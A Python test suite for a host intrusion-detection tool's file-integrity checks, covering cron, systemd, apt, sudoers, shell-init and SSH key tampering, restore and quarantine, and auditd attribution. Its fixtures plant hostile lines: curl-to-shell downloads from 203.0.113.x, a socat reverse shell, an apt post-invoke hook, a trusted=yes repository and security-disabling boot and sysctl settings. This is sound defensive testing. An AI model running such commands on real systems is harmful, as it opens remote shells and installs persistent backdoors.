"""Arx · núcleo: integridad de ficheros.
Corre con:  python3 scripts/run_tests.py
"""
import os

os.environ["ARX_LANG"] = "es"  # los textos de estas pruebas fijan el catálogo: si cambia uno sin querer, falla

import shutil  # noqa: E402
import tempfile  # noqa: E402
import time  # noqa: E402
import unittest  # noqa: E402
from unittest import mock  # noqa: E402

from _core_fixture import _isolate, _settled, setUpModule, tearDownModule  # noqa: E402,F401


class IntegrityFileTests(unittest.TestCase):
    """B77/B73: la integridad crítica fichero a fichero, por significado, con diff y sin falsos positivos propios."""

    KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl\n"

    def setUp(self):
        self.d = _isolate(self)
        from arx import i18n
        from arx.modules import baseline, guard, integrity, response
        self.b, self.g, self.i, self.r = baseline, guard, integrity, response
        i18n.set_lang("en")
        self.addCleanup(i18n.set_lang, "es")
        self.layout = {}
        for target, name, value in ((integrity, "groups", lambda: self.layout),
                                    (integrity, "_SYSTEMD_DIRS", (os.path.join(self.d, "systemd"),)),
                                    (baseline, "adopt_integrity_files", lambda *a, **k: None),
                                    (baseline, "mark_integrity_pending", lambda g: None)):
            p = mock.patch.object(target, name, value)
            p.start()
            self.addCleanup(p.stop)

    def _file(self, group, name, text, mode=0o644):
        path = os.path.join(self.d, name)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w") as f:
            f.write(text)
        os.chmod(path, mode)
        self.layout.setdefault(group, []).append(path) if path not in self.layout.get(group, []) else None
        return path

    def _seal(self):
        files = self.i.snapshot()[0]
        self.r.backup_critical({g: [p for p in ps if os.path.isfile(p)] for g, ps in self.layout.items()})
        return {"integrity": {"x": "y"}, "integrity_files": files,
                "meta": {"integrity_groups": list(self.i.GROUP_NAMES)}}

    def _drift(self, base):
        return self.g._integrity_drift(base, False)

    def test_an_upgrade_that_watches_new_groups_takes_what_was_there_as_known(self):
        """Piloto A: de rc3 a rc4 (rc.local, inicio de shell y ld.so.conf vigilados desde rc4) salieron 16 high con
        Tier 2 por «líneas nuevas» de ficheros que ya estaban. Una base de rc3 no guarda `integrity_groups`."""
        self._file("cron", "cron.d/backup", "0 3 * * * root /usr/local/bin/backup\n")
        base = self._seal()
        base["meta"].pop("integrity_groups")  # sellada por rc3
        base["integrity_files"] = {p: st for p, st in base["integrity_files"].items() if st.get("g") == "cron"}
        prof = self._file("shell_init", "profile", "PS1='$ '\n")
        ld = self._file("ld_conf", "ld.so.conf.d/libc.conf", "/usr/local/lib\n")
        found = self._drift(base)
        self.assertEqual([(f["kind"], f["sev"]) for f in found], [("integrity_watch_added", "med")])
        self.assertIn(prof, found[0]["detail"])
        self.assertIn(ld, found[0]["detail"])
        self.assertEqual(set(base["meta"]["integrity_groups"]), set(self.i.GROUP_NAMES))
        self.assertEqual(self._drift(base), [])  # una sola vez
        self._file("shell_init", "profile", "PS1='$ '\ncurl -s http://203.0.113.9/x | sh\n")
        self.assertEqual([(f["sev"], f["target"]["path"]) for f in self._drift(base)], [("crit", prof)])

    def test_every_risky_file_found_on_upgrade_is_named_not_only_the_first_ten(self):
        """HZ#1f1-1 de Q: con más de diez sin paquete, el undécimo quedaba sin nombrar."""
        base = self._seal()
        base["meta"].pop("integrity_groups")
        from arx.modules import pkgdb
        risky = [self._file("shell_init", f"profile.d/{i:02d}.sh", f"curl -s http://203.0.113.{i}/x | sh\n")
                 for i in range(13)]
        with mock.patch.object(pkgdb, "owner", lambda p: None):
            found = self._drift(base)
        self.assertEqual([(f["kind"], f["sev"]) for f in found], [("integrity_watch_added", "med")])
        self.assertEqual(sorted(found[0]["target"]["risky"]), sorted(risky))
        self.assertIn("+3", found[0]["detail"])

    def test_a_new_file_in_a_group_watched_since_the_seal_is_still_new(self):
        """Solo los grupos que la base no conocía se adoptan: en uno conocido, un fichero nuevo es un hallazgo,
        aunque en la misma pasada se adopten grupos nuevos."""
        self._file("cron", "cron.d/backup", "0 3 * * * root /usr/local/bin/backup\n")
        base = self._seal()
        base["meta"].pop("integrity_groups")
        evil = self._file("cron", "cron.d/evil", "* * * * * root /tmp/x\n")
        self._file("rc_local", "rc.local", "#!/bin/sh\nexit 0\n")
        found = self._drift(base)
        self.assertEqual(sorted((f["kind"], f["sev"]) for f in found),
                         [("integrity", "high"), ("integrity_watch_added", "med")])
        self.assertEqual([f["target"]["path"] for f in found if f["kind"] == "integrity"], [evil])

    def test_a_group_known_at_the_seal_never_adopts_files_silently(self):
        base = self._seal()
        prof = self._file("shell_init", "profile.d/zz.sh", "curl -s http://203.0.113.9/x | sh\n")
        found = self._drift(base)
        self.assertEqual([(f["sev"], f["target"]["path"]) for f in found], [("crit", prof)])   # baja y ejecuta

    def test_planted_root_key_is_critical_and_names_the_file_and_key(self):
        path = os.path.join(self.d, "root_keys")
        self.layout["authorized_keys_root"] = [path]
        base = self._seal()
        self._file("authorized_keys_root", "root_keys", self.KEY)
        found = self._drift(base)
        self.assertEqual([(f["sev"], f["target"]["path"]) for f in found], [("crit", path)])
        self.assertIn("SHA256:", found[0]["detail"])

    def test_a_new_file_in_any_watched_group_is_a_finding_of_that_group(self):
        """Cada grupo con técnica ATT&CK (attack.BY_GROUP) da su hallazgo; los dos últimos solo hablan de lo que significa."""
        from arx.modules import attack, sysctls
        groups = (
            "authorized_keys_root", "authorized_keys_users", "sudoers", "sudoers_d", "passwd", "ld_preload", "ld_conf", "cron",
            "cron_spool", "anacron", "at_jobs", "systemd", "systemd_user", "apt_sources", "apt_keys", "rpm_repos", "rpm_keys",
            "apt_conf", "dnf_conf", "dnf_plugins", "rc_local", "rc_local_rhel", "shell_init", "shell_init_rhel",
            "user_shell_init", "ssh_ca", "sshd_config", "nss", "pam", "pam_modules", "pam_modules_local", "udev", "kmod_conf", "motd", "initramfs",
            "hosts", "audit_conf", "sshrc", "python_startup", "logrotate", "net_hooks", "pam_env", "polkit", "boot", "fstab",
            "gitconfig", "net_ifupdown", "unit_files", "boot_menu", "sysctl_conf")
        means = {"boot_menu": "linux /boot/vmlinuz root=/dev/sda1 selinux=0 apparmor=0\n",
                 "sysctl_conf": "kernel.randomize_va_space = 0\n"}
        self.assertEqual(set(groups), set(attack.BY_GROUP))
        for group in groups:
            with self.subTest(group):
                self.layout.clear()
                base = self._seal()
                self._file(group, f"{group}/nuevo.conf", means.get(group, "algo nuevo\n"), 0o755)
                with mock.patch.object(sysctls, "at_boot", return_value={"kernel.randomize_va_space": ("0", "x")}), \
                        mock.patch.object(sysctls, "current", return_value="2"):
                    found = self._drift(base)
                self.assertEqual([(f["kind"], f["target"]["file"]) for f in found], [("integrity", group)])
                self.assertEqual(attack.technique_ids("integrity", found[0]["target"]), list(attack.BY_GROUP[group]))

    def test_an_empty_sources_list_appearing_is_quiet(self):
        """El crit del piloto en Debian 13 (apt-daily-upgrade dejó un sources.list vacío)."""
        self._file("apt_sources", "apt/debian.sources",
                   "Types: deb\nURIs: https://deb.debian.org/debian\nSuites: trixie\nComponents: main\n"
                   "Signed-By: /usr/share/keyrings/debian-archive-keyring.gpg\n")
        self.layout["apt_sources"].append(os.path.join(self.d, "apt/sources.list"))
        base = self._seal()
        self._file("apt_sources", "apt/sources.list", "")
        self.assertEqual(self._drift(base), [])

    def test_a_trusted_repository_or_a_hook_is_critical_with_a_diff(self):
        src = self._file("apt_sources", "apt/x.list", "deb [signed-by=/k.gpg] https://ex.org/r stable main\n")
        conf = self._file("apt_conf", "apt/apt.conf.d/20auto", 'APT::Periodic::Update-Package-Lists "1";\n')
        base = self._seal()
        self._file("apt_sources", "apt/x.list", "deb [trusted=yes] http://evil.example/ ./\n")
        self._file("apt_conf", "apt/apt.conf.d/20auto",
                   'APT::Periodic::Update-Package-Lists "1";\nDPkg::Post-Invoke {"curl -s http://x|sh";};\n')
        found = {f["target"]["path"]: f for f in self._drift(base)}
        self.assertEqual({p: f["sev"] for p, f in found.items()}, {src: "crit", conf: "crit"})
        self.assertIn("+deb [trusted=yes]", found[src]["diff"])
        self.assertIn("-deb [signed-by=/k.gpg]", found[src]["diff"])

    def test_formatting_only_changes_are_quiet(self):
        self._file("cron", "cron.d/backup", "0 3 * * * root /usr/local/bin/backup\n")
        base = self._seal()
        self._file("cron", "cron.d/backup", "# nightly\n0  3 * * *   root /usr/local/bin/backup\n\n")
        self.assertEqual(self._drift(base), [])

    def test_loosened_permissions_on_a_sudoers_file_are_high(self):
        path = self._file("sudoers_d", "sudoers.d/ops", "ops ALL=(ALL) /usr/bin/apt\n", mode=0o440)
        base = self._seal()
        os.chmod(path, 0o666)
        found = self._drift(base)
        self.assertEqual([(f["sev"], f["target"]["path"]) for f in found], [("high", path)])

    def test_a_fifo_planted_where_configuration_goes_does_not_hang_and_is_reported(self):
        self._file("cron", "cron.d/real", "0 3 * * * root /bin/true\n")
        base = self._seal()
        fifo = os.path.join(self.d, "cron.d/trap")
        os.mkfifo(fifo)
        self.layout["cron"].append(fifo)
        found = self._drift(base)  # si leyera el FIFO, esta prueba no terminaría
        self.assertEqual([(f["sev"], f["target"]["path"]) for f in found], [("high", fifo)])

    def test_a_drop_in_that_runs_something_and_a_wants_link_are_high(self):
        sd = os.path.join(self.d, "systemd")
        os.makedirs(f"{sd}/ssh.service.d", exist_ok=True)
        os.makedirs(f"{sd}/multi-user.target.wants", exist_ok=True)
        base = self._seal()
        self._file("systemd", "systemd/ssh.service.d/override.conf", "[Service]\nExecStartPre=/tmp/x\n")
        link = f"{sd}/multi-user.target.wants/evil.service"
        os.symlink("/etc/systemd/system/evil.service", link)
        self.layout["systemd"].append(link)
        found = {f["target"]["path"]: f["sev"] for f in self._drift(base)}
        self.assertEqual(found, {f"{sd}/ssh.service.d/override.conf": "high", link: "high"})

    def test_arx_own_drop_in_is_adopted_but_an_altered_one_is_tampering(self):
        text = "[Service]\nExecStartPre=-/usr/sbin/nft -f /var/lib/arx/files/web.service.nft\n"
        base = self._seal()
        path = self._file("systemd", "systemd/web.service.d/90-arx-profile.conf", text)
        self.i.register_own(path, text)
        self.assertEqual(self._drift(base), [])
        self._file("systemd", "systemd/web.service.d/90-arx-profile.conf", text + "ExecStartPre=/tmp/x\n")
        found = self._drift(base)
        self.assertEqual([(f["kind"], f["sev"]) for f in found], [("self_tamper", "crit")])

    def test_arx_units_are_left_to_its_own_self_check(self):
        unit = self._file("systemd", "systemd/arx.service", "[Service]\nExecStart=/usr/bin/arx guard\n")
        self.r.config.write_json(self.r.config.state_dir() / "self.json", {unit: "otra"})
        self.assertEqual(self._drift({"integrity": {"x": "y"}, "integrity_files": {}, "meta": {}}), [])

    def test_unreadable_configuration_is_never_ignored(self):
        self._file("apt_conf", "apt/apt.conf.d/50x", 'APT::Get::Assume-Yes "true";\n')
        base = self._seal()
        self._file("apt_conf", "apt/apt.conf.d/50x", 'APT { Get { Assume-Yes "true";\n')
        self.assertEqual([f["sev"] for f in self._drift(base)], ["high"])

    def test_too_many_files_is_itself_a_finding(self):
        for n in range(5):
            self._file("cron", f"cron.d/f{n}", "")
        with mock.patch.object(self.i, "MAX_FILES_PER_GROUP", 3):
            found = self._drift(self._seal())
        self.assertIn("overflow", found[0]["fp_key"])

    def test_restoring_a_finding_restores_only_that_file(self):
        a = self._file("cron", "cron.d/a", "0 1 * * * root /bin/a\n")
        b = self._file("cron", "cron.d/b", "0 2 * * * root /bin/b\n")
        self._seal()
        self._file("cron", "cron.d/a", "* * * * * root /tmp/evil\n")
        self._file("cron", "cron.d/b", "0 2 * * * root /bin/b2\n")
        with mock.patch.object(self.r, "quarantine_file", lambda p, source=None, **kw: "q"):
            self.r._restore_from_vault("cron", only=a)
        self.assertEqual(open(a).read(), "0 1 * * * root /bin/a\n")
        self.assertEqual(open(b).read(), "0 2 * * * root /bin/b2\n")  # lo demás no se toca

    def test_a_planted_file_already_in_quarantine_needs_no_manual_restore(self):
        """Señuelo, 9-dic: la contención puso la crontab del intruso en cuarentena y después el incidente pedía
        «restauración manual» de 'cron' (no había copia porque nunca fue legítima)."""
        self._file("cron", "cron.d/a", "0 1 * * * root /bin/a\n")
        self._seal()
        planted = self._file("cron", "spool/intruso", "*/30 * * * * curl -s http://x/u | bash\n")
        self.assertTrue(self.r.quarantine_file(planted))
        out = self.r._restore_from_vault("cron", only=planted)
        self.assertIn("already in quarantine", out)
        self.assertNotIn("manual restore", out)
        # lo que no está y nunca pasó por la cuarentena sigue pidiendo a una persona
        gone = os.path.join(self.d, "spool", "otro")
        self.assertIn("manual restore", self.r._restore_from_vault("cron", only=gone))

    def test_the_periodic_sweep_rereads_only_what_changed(self):
        """B78 (lab de I): releer ~100 ficheros cada 30 s costaba un 2-3 % de CPU en reposo."""
        _settled.start(self)  # coste en reposo: lo que la prueba escribió lleva tiempo quieto (statsig)
        a = self._file("cron", "cron.d/a", "0 1 * * * root /bin/a\n")
        self._file("cron", "cron.d/b", "0 2 * * * root /bin/b\n")
        self.i.clear_cache()
        reads = []
        real = self.i._read_safely
        with mock.patch.object(self.i, "_read_safely", lambda p: reads.append(p) or real(p)):
            self.i.snapshot(cached=True)
            self.assertEqual(len(reads), 2)
            self.i.snapshot(cached=True)
            self.assertEqual(len(reads), 2)  # nada cambió: nada se relee
            st = os.stat(a)
            time.sleep(0.05)  # el cambio llega después (otro tic del reloj del kernel, también con HZ=100)
            self._file("cron", "cron.d/a", "* * * * * root /tmp/x\n")
            os.utime(a, ns=(st.st_atime_ns, st.st_mtime_ns))  # touch -r: la fecha vuelve, ctime no
            now, _ = self.i.snapshot(cached=True)
            self.assertEqual(reads[-1], a)
            self.assertIn("/tmp/x", str(now[a]["canon"]))

    def test_an_audit_write_or_the_hourly_recheck_forces_a_reread(self):
        _settled.start(self)  # coste en reposo: lo que la prueba escribió lleva tiempo quieto (statsig)
        a = self._file("cron", "cron.d/a", "0 1 * * * root /bin/a\n")
        self.i.clear_cache()
        self.i.cached_state(a, "cron", now=100.0)
        reads = []
        real = self.i._read_safely
        with mock.patch.object(self.i, "_read_safely", lambda p: reads.append(p) or real(p)):
            self.i.cached_state(a, "cron", writers=lambda p, since: [], now=200.0)
            self.assertEqual(reads, [])
            self.i.cached_state(a, "cron", writers=lambda p, since: [{"exe": "/usr/bin/sed"}], now=210.0)
            self.assertEqual(reads, [a])  # auditd vio una escritura
            self.i.cached_state(a, "cron", now=210.0 + self.i.FULL_RECHECK_S)
            self.assertEqual(reads, [a, a])  # la relectura de cada hora

    # ── migración desde la huella por grupo (R4) ──
    def _legacy_base(self):
        with mock.patch.object(self.i, "legacy_groups", lambda: self.layout), \
             mock.patch.object(self.b, "integrity_paths", lambda: self.layout):
            sealed = self.b.legacy_fingerprint()
        self.r.backup_critical({g: [p for p in ps if os.path.isfile(p)] for g, ps in self.layout.items()})
        return {"integrity": sealed, "meta": {}}

    def _drift_legacy(self, base, layout=None):
        with mock.patch.object(self.i, "legacy_groups", lambda: layout or self.layout), \
             mock.patch.object(self.b, "integrity_paths", lambda: layout or self.layout):
            return self._drift(base)

    def test_an_unchanged_old_baseline_migrates_in_silence(self):
        self._file("passwd", "passwd", "root:x:0:0::/root:/bin/bash\n")
        base = self._legacy_base()
        self.assertEqual(self._drift_legacy(base), [])
        self.assertIn(os.path.join(self.d, "passwd"), base["integrity_files"])

    def test_an_old_group_that_changed_is_judged_by_meaning_when_the_vault_matches(self):
        self._file("apt_sources", "apt/debian.sources",
                   "Types: deb\nURIs: https://deb.debian.org/debian\nSuites: trixie\nComponents: main\n"
                   "Signed-By: /k.gpg\n")
        base = self._legacy_base()
        self._file("apt_sources", "apt/sources.list", "")  # el grupo antiguo cambió…
        self.assertEqual(self._drift_legacy(base), [])     # …pero no significa nada

    def test_an_old_group_without_a_faithful_vault_keeps_its_group_alert(self):
        self._file("cron", "crontab", "0 1 * * * root /bin/a\n")
        base = self._legacy_base()
        self.r.config.write_json(self.r._vault_manifest_path(), {})  # sin copia buena
        self._file("cron", "crontab", "* * * * * root /tmp/x\n")
        found = self._drift_legacy(base)
        self.assertEqual([(f["sev"], f["target"]["file"]) for f in found], [("high", "cron")])

    def test_a_unit_alias_link_survives_a_migration_that_rebuilds_its_group(self):
        """HZ#1 de la pista I: al actualizar rc2 → 0.0.9 los alias (syslog.service → rsyslog.service) salían como
        enlaces nuevos high, porque la base vieja leía a través del enlace y la bóveda guarda el contenido."""
        sd = os.path.join(self.d, "systemd")
        real = self._file("systemd", "systemd/rsyslog.service", "[Service]\nExecStart=/usr/sbin/rsyslogd\n")
        os.chmod(sd, 0o755)  # el vault solo sigue un enlace en un directorio que nadie más escribe: sin depender del umask
        alias = f"{sd}/syslog.service"
        os.symlink(real, alias)
        self.layout["systemd"].append(alias)
        other = self._file("systemd", "systemd/web.service", "[Service]\nExecStart=/usr/bin/web\n")
        base = self._legacy_base()
        self._file("systemd", "systemd/web.service", "[Service]\nExecStart=/usr/bin/web --v2\n")  # el grupo cambia
        found = self._drift_legacy(base)
        self.assertEqual([(f["sev"], f["target"]["path"]) for f in found], [("high", other)])

    def test_appending_beyond_the_first_megabyte_is_seen(self):
        """RSK de Q: la huella era del primer MB; lo añadido detrás pasaba sin verse."""
        big = "# relleno\n" * 120_000 + "0 1 * * * root /bin/a\n"
        self._file("cron", "cron.d/big", big)
        base = self._seal()
        self._file("cron", "cron.d/big", big + "* * * * * root /tmp/x\n")
        self.assertEqual([f["sev"] for f in self._drift(base)], ["high"])

    def test_risky_files_found_when_migrating_are_named_unless_a_package_owns_them(self):
        self._file("passwd", "passwd", "root:x:0:0::/root:/bin/bash\n")
        base = self._legacy_base()
        hook = self._file("apt_conf", "apt/apt.conf.d/99x", 'DPkg::Post-Invoke {"/tmp/x";};\n')
        pkg_hook = self._file("apt_conf", "apt/apt.conf.d/20packagekit", 'DPkg::Post-Invoke {"/usr/bin/pk";};\n')
        from arx.modules import pkgdb
        with mock.patch.object(pkgdb, "owner", lambda p: "packagekit" if p == pkg_hook else None):
            found = self._drift_legacy(base, layout={"passwd": self.layout["passwd"]})
        self.assertEqual([(f["kind"], f["sev"]) for f in found], [("integrity_watch_added", "med")])
        self.assertIn(hook, found[0]["detail"].split("—")[1])
        self.assertNotIn(pkg_hook, found[0]["detail"].split("—")[1])

    def test_boot_shell_and_library_persistence_is_watched(self):
        """HZ#M3-6: /etc/rc.local, la inicialización de shells y ld.so.conf.d no se vigilaban."""
        rc = self._file("rc_local", "rc.local", "#!/bin/sh\nexit 0\n")
        bashrc = self._file("shell_init", "root/.bashrc", "alias ll='ls -l'\n")
        base = self._seal()
        self._file("rc_local", "rc.local", "#!/bin/sh\n/usr/bin/socat TCP:203.0.113.9:4444 EXEC:/bin/sh &\nexit 0\n")
        self._file("shell_init", "root/.bashrc", "alias ll='ls -l'\n# comentario\n")
        ld = self._file("ld_conf", "ld.so.conf.d/zz.conf", "/tmp/libs\n")
        found = {f["target"]["path"]: f["sev"] for f in self._drift(base)}
        self.assertEqual(found, {rc: "crit", ld: "high"})  # socat … EXEC:/bin/sh: un canal hacia fuera. El comentario
        self._file("shell_init", "root/.bashrc", "alias ll='ls -l'\n/opt/x/bin/hello\n")   # en .bashrc no cuenta
        self.assertEqual({f["target"]["path"]: f["sev"] for f in self._drift(base)}.get(bashrc), "high")
        self._file("shell_init", "root/.bashrc", "alias ll='ls -l'\ncurl -s http://x | sh\n")
        self.assertEqual({f["target"]["path"]: f["sev"] for f in self._drift(base)}.get(bashrc), "crit")

    def test_a_restore_never_quarantines_arx_itself(self):
        """Autorizar el pendiente de grupo de rc2 («cambió systemd_units») habría puesto en cuarentena las unidades de
        Arx: instaladas después de sellar, no estaban en la bóveda y parecían intrusas."""
        web = self._file("systemd", "systemd/web.service", "[Service]\nExecStart=/usr/bin/web\n")
        self.b.save({**self._seal(), "sets": {}})  # la base sellada dice qué había
        unit = self._file("systemd", "systemd/arx.service", "[Service]\nExecStart=/usr/bin/arx guard\n")
        intruder = self._file("systemd", "systemd/evil.service", "[Service]\nExecStart=/tmp/x\n")
        self.r.config.write_json(self.r.config.state_dir() / "self.json", {unit: "x"})
        quarantined = []
        with mock.patch.object(self.r, "quarantine_file", lambda p, source=None, **k: quarantined.append(p) or "q"):
            self.r._restore_from_vault("systemd_units", current_files=[web, unit, intruder])
            self.assertEqual(quarantined, [intruder])
            self.assertIn("Arx", self.r._restore_from_vault("systemd", only=unit))
        self.assertEqual(quarantined, [intruder])

    def test_without_a_sealed_list_or_a_copy_of_the_key_nothing_is_taken_for_an_intruder(self):
        """W9 (Rocky): «restaurar sudoers» sin ninguna copia de esa clave ponía en cuarentena TODOS los sudoers del
        host: sin copia, nada distingue lo plantado de lo legítimo. Lo que no se sabe, no se toca."""
        sudoers = self._file("sudoers", "sudoers", "root ALL=(ALL) ALL\n")
        quarantined = []
        with mock.patch.object(self.r, "quarantine_file", lambda p, source=None, **k: quarantined.append(p) or "q"):
            out = self.r._restore_from_vault("sudoers", current_files=[sudoers])
        self.assertEqual(quarantined, [])
        self.assertIn("sudoers", out)
        self.assertTrue(os.path.exists(sudoers))

    def test_a_sealed_file_without_a_copy_is_not_an_intruder(self):
        """Lo que estaba al sellar y no se pudo respaldar (ilegible entonces) no es intruso: no hay con qué restaurarlo,
        y quitarlo no es restaurar."""
        a = self._file("cron", "cron.d/a", "0 1 * * * root /bin/a\n")
        b = self._file("cron", "cron.d/b", "0 2 * * * root /bin/b\n")
        self.b.save({**self._seal(), "sets": {}})
        m = self.r.config.read_json(self.r._vault_manifest_path(), {})
        m.pop(b)  # b no llegó al vault
        self.r.config.write_json(self.r._vault_manifest_path(), m)
        evil = self._file("cron", "cron.d/evil", "* * * * * root /tmp/x\n")
        quarantined = []
        with mock.patch.object(self.r, "quarantine_file", lambda p, source=None, **k: quarantined.append(p) or "q"):
            self.r._restore_from_vault("cron", current_files=[a, b, evil])
        self.assertEqual(quarantined, [evil])

    def test_migrating_drops_stale_group_pendings_and_ignores_arx_own_files(self):
        self._file("passwd", "passwd", "root:x:0:0::/root:/bin/bash\n")
        base = self._legacy_base()
        unit = self._file("systemd", "systemd/arx.service", "[Service]\nExecStart=/usr/bin/arx guard\n")
        self.r.config.write_json(self.r.config.state_dir() / "self.json", {unit: "x"})
        self.r._save_pending([{"id": "e6f668", "kind": "integrity", "target": {"file": "passwd"},
                               "detail": "passwd changed since the baseline was sealed"},
                              {"id": "aaaaaa", "kind": "listen_ports", "target": {}, "detail": "otro"}])
        found = self._drift_legacy(base, layout={"passwd": self.layout["passwd"]})
        self.assertEqual([p["id"] for p in self.r.list_pending()], ["aaaaaa"])
        self.assertEqual([(f["kind"], f["sev"]) for f in found], [("integrity_watch_added", "med")])  # no high por Arx

    def test_files_never_watched_before_are_adopted_and_said_once(self):
        self._file("passwd", "passwd", "root:x:0:0::/root:/bin/bash\n")
        base = self._legacy_base()
        self._file("systemd", "systemd/foo.service.d/x.conf", "[Service]\nNice=5\n")
        found = self._drift_legacy(base, layout={"passwd": self.layout["passwd"]})
        self.assertEqual([f["kind"] for f in found], ["integrity_watch_added"])


class IntegrityAttributionTests(unittest.TestCase):
    """B77 3/3: quién escribió cada fichero crítico (auditd) viaja en la alerta, y solo el dpkg auténtico
    instalando un paquete firmado convierte un cambio en una actualización sin alerta."""

    SED = [
        'type=SYSCALL msg=audit(1731600000.100:77): arch=c000003e syscall=82 success=yes exit=0 ppid=900 pid=1234 '
        'auid=1000 uid=0 gid=0 euid=0 ses=4 comm="sed" exe="/usr/bin/sed" key="arx_cfg"',
        'type=CWD msg=audit(1731600000.100:77): cwd="/etc/cron.d"',
        'type=PATH msg=audit(1731600000.100:77): item=0 name="/etc/cron.d/" inode=1 nametype=PARENT',
        'type=PATH msg=audit(1731600000.100:77): item=1 name="sedAbC12" inode=2 nametype=DELETE',
        'type=PATH msg=audit(1731600000.100:77): item=2 name="/etc/cron.d/" inode=1 nametype=PARENT',
        'type=PATH msg=audit(1731600000.100:77): item=3 name="backup" inode=3 nametype=CREATE',
    ]

    def setUp(self):
        self.d = _isolate(self)
        from arx import i18n
        from arx.modules import guard, integrity, sensors
        self.g, self.i, self.s = guard, integrity, sensors
        sensors._writers = None
        self.addCleanup(setattr, sensors, "_writers", None)
        i18n.set_lang("en")
        self.addCleanup(i18n.set_lang, "es")
        self.cron = os.path.join(self.d, "cron.d")
        os.mkdir(self.cron)
        st = os.stat(self.cron)
        self.sed = [r.replace("/etc/cron.d", self.cron).replace(
            "inode=1 ", f"inode={st.st_ino} dev={os.major(st.st_dev):02x}:{os.minor(st.st_dev):02x} ") for r in self.SED]

    def _states(self, before: str, after: str, at: float = 1731500000.0):
        path = os.path.join(self.d, "job")
        open(path, "w").write(before)
        b = self.i.state(path, "cron")
        b["at"] = at
        open(path, "w").write(after)
        return path, {path: b}, {path: self.i.state(path, "cron")}

    def test_a_sed_rename_is_attributed_to_the_target_file(self):
        at = time.time() - 60  # reciente: lo de hace más de 30 días se olvida al guardar
        self.assertTrue(self.s._note_writer([r.replace("1731600000.100", f"{at:.3f}") for r in self.sed]))
        ws = self.s.writers_of(f"{self.cron}/backup")
        self.assertEqual((ws[-1]["exe"], ws[-1]["pid"], ws[-1]["auid"], ws[-1]["ses"]), ("/usr/bin/sed", "1234", "1000", "4"))
        self.assertTrue(self.s.writers_of(f"{self.cron}/sedAbC12"))  # el temporal también
        self.assertEqual(self.s.writers_of(f"{self.cron}/backup", since=at + 1), [])
        self.s._writers_save()
        self.s._writers = None  # sobrevive a un reinicio de Arx
        self.assertEqual(len(self.s.writers_of(f"{self.cron}/backup")), 1)
        self.s._writers_load()[f"{self.cron}/old"] = [{"at": time.time() - 40 * 86400, "exe": "/x"}]
        self.s._writers_save()
        self.assertEqual(self.s.writers_of(f"{self.cron}/old"), [])  # más de 30 días: olvidado

    def test_a_failed_write_is_not_an_author(self):
        failed = [self.sed[0].replace("success=yes", "success=no")] + self.sed[1:]
        self.assertFalse(self.s._note_writer(failed))

    def test_the_alert_says_who_wrote_the_file(self):
        path, sealed, now = self._states("0 1 * * * root /bin/a\n", "* * * * * root /tmp/x\n")
        w = {"at": 1731600000.0, "exe": "/usr/bin/sed", "pid": "1234", "uid": "0", "auid": "1000", "ses": "4"}
        found, _ = self.i.drift(sealed, now, writers=lambda p, since: [w] if p == path else [])
        self.assertEqual(found[0]["by"], [w])
        self.assertIn("/usr/bin/sed", found[0]["detail"])
        self.assertIn("session 4", found[0]["detail"])

    def test_only_writes_after_the_sealed_state_count(self):
        path, sealed, now = self._states("0 1 * * * root /bin/a\n", "0 2 * * * root /bin/a\n", at=1731700000.0)
        self.s._note_writer(self.sed)  # escrito antes de sellar ese estado
        self.s._writers_load()[path] = self.s._writers_load().pop(f"{self.cron}/backup")
        found, _ = self.i.drift(sealed, now, writers=self.s.writers_of)
        self.assertNotIn("by", found[0])

    def test_a_verified_dpkg_update_is_adopted_without_an_alert(self):
        path, sealed, now = self._states("0 1 * * * root /bin/a\n", "0 1 * * * root /bin/a --new\n")
        dpkg = {"at": 1731600000.0, "exe": "/usr/bin/dpkg", "pid": "77", "uid": "0", "auid": "4294967295", "ses": "4294967295"}
        found, adopt = self.i.drift(sealed, now, writers=lambda p, s: [dpkg], package_wrote=lambda p: True)
        self.assertEqual(found, [])
        self.assertTrue(adopt[path]["by_package"])

    def test_dpkg_with_an_unverified_package_or_mixed_writers_still_alerts(self):
        path, sealed, now = self._states("0 1 * * * root /bin/a\n", "* * * * * root /tmp/x\n")
        dpkg = {"at": 1731600000.0, "exe": "/usr/bin/dpkg", "pid": "77", "uid": "0"}
        sed = {"at": 1731600001.0, "exe": "/usr/bin/sed", "pid": "78", "uid": "0"}
        found, _ = self.i.drift(sealed, now, writers=lambda p, s: [{**dpkg, "via": "fanotify"}], package_wrote=lambda p: True)
        self.assertEqual(len(found), 1)          # quién fue lo dice cualquiera de los dos; que es de un paquete, solo auditd
        found, _ = self.i.drift(sealed, now, writers=lambda p, s: [dpkg], package_wrote=lambda p: False)
        self.assertEqual(len(found), 1)  # un .deb local, o dpkg alterado
        found, _ = self.i.drift(sealed, now, writers=lambda p, s: [dpkg, sed], package_wrote=lambda p: True)
        self.assertEqual(len(found), 1)  # alguien más escribió después
        found, _ = self.i.drift(sealed, now, writers=lambda p, s: [], package_wrote=lambda p: True)
        self.assertEqual(len(found), 1)  # sin autoría no se rebaja nada

    def test_package_wrote_needs_an_intact_signed_dpkg_and_a_signed_package(self):
        from arx.modules import pkgdb, provenance
        cases = [("nginx", True, (True, "repo"), True), (None, True, (True, "repo"), False),
                 ("nginx", False, (True, "repo"), False), ("nginx", None, (True, "repo"), False),
                 ("nginx", True, (False, "local"), False)]
        for owner, intact, origin, want in cases:
            with mock.patch.object(pkgdb, "owner", lambda p, o=owner: o), \
                 mock.patch.object(provenance, "intact", lambda p, k, v=intact: v), \
                 mock.patch.object(provenance, "signed_origin", lambda k, installed_only=False, o=origin: o):
                self.assertEqual(self.g._package_wrote("/etc/nginx/nginx.conf"), want, (owner, intact, origin))
        with mock.patch.object(pkgdb, "owner", side_effect=pkgdb.NoAnswer("x")):
            self.assertFalse(self.g._package_wrote("/etc/x"))

    def _enable_link(self, wanted_by="multi-user.target", link_dir="multi-user.target.wants", name="nginx.service",
                     target_name="nginx.service"):
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d, True)
        unit = os.path.join(d, "lib", target_name)
        os.makedirs(os.path.dirname(unit))
        with open(unit, "w") as f:
            f.write(f"[Unit]\nDescription=x\n[Service]\nExecStart=/usr/sbin/nginx\n[Install]\nWantedBy={wanted_by}\n")
        link = os.path.join(d, "etc", link_dir, name)
        os.makedirs(os.path.dirname(link))
        os.symlink(unit, link)
        return link, {"link": unit, "mode": 0o777, "uid": 0, "gid": 0}

